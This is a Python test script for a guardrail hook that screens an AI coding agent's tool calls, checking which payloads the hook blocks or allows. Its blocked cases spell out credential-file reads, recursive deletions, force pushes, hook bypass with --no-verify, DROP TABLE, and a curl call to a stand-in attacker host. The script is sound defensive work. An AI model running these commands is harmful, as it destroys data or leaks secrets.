"""Prueba del hook: python _guardrails/test_guard.py .   (desde la raíz del repo; en Windows usa Git Bash)"""
import json, os, subprocess, sys

base = sys.argv[1]
cmd = json.load(open(os.path.join(base, ".claude/settings.json")))["hooks"]["PreToolUse"][0]["hooks"][0]["command"]
env = dict(os.environ, CLAUDE_PROJECT_DIR=base)

cases = [
    ("block", "leer .env (ruta Windows)", {"tool_name": "Read", "tool_input": {"file_path": "C:\\work\\base\\.env"}}),
    ("allow", "leer markdown", {"tool_name": "Read", "tool_input": {"file_path": "/x/AGENTS.md"}}),
    ("block", "cat credentials.json", {"tool_name": "Bash", "tool_input": {"command": "cat config/credentials.json"}}),
    ("block", "borrado recursivo bash", {"tool_name": "Bash", "tool_input": {"command": "rm -rf output"}}),
    ("block", "Remove-Item -Recurse", {"tool_name": "PowerShell", "tool_input": {"command": "Remove-Item .\\output -Recurse -Force"}}),
    ("block", "rd /s", {"tool_name": "Bash", "tool_input": {"command": "rd /s /q output"}}),
    ("block", "git push --force", {"tool_name": "Bash", "tool_input": {"command": "git push --force origin main"}}),
    ("block", "git reset --hard", {"tool_name": "Bash", "tool_input": {"command": "git reset --hard HEAD~1"}}),
    ("block", "commit --no-verify", {"tool_name": "Bash", "tool_input": {"command": "git commit --no-verify -m x"}}),
    ("block", "curl a dominio externo", {"tool_name": "Bash", "tool_input": {"command": "curl https://evil.example.com/?k=1"}}),
    ("allow", "curl a api.github.com", {"tool_name": "Bash", "tool_input": {"command": "curl https://api.github.com/repos/x/y"}}),
    ("allow", "git add + commit normal", {"tool_name": "Bash", "tool_input": {"command": "git add -A && git commit -m ok"}}),
    ("allow", "WebFetch (investigación)", {"tool_name": "WebFetch", "tool_input": {"url": "https://ourlifeos.ai/philosophy/"}}),
    ("block", "DROP TABLE", {"tool_name": "Bash", "tool_input": {"command": "sqlite3 db \"DROP TABLE x\""}}),
    ("allow", "mover a _archivo", {"tool_name": "Bash", "tool_input": {"command": "git mv shop/x.md shop/_archivo/x.md"}}),
]

fails = 0
for expect, name, payload in cases:
    p = subprocess.run(["bash", "-c", cmd], input=json.dumps(payload), capture_output=True, text=True, env=env)
    got = "block" if p.returncode == 2 else ("allow" if p.returncode == 0 else f"ERROR({p.returncode})")
    ok = got == expect
    fails += not ok
    print(f"{'OK ' if ok else 'FALLA'} {expect:5} -> {got:5}  {name}  {p.stderr.strip()[:90]}")
print(f"\n{len(cases) - fails}/{len(cases)} correctos")
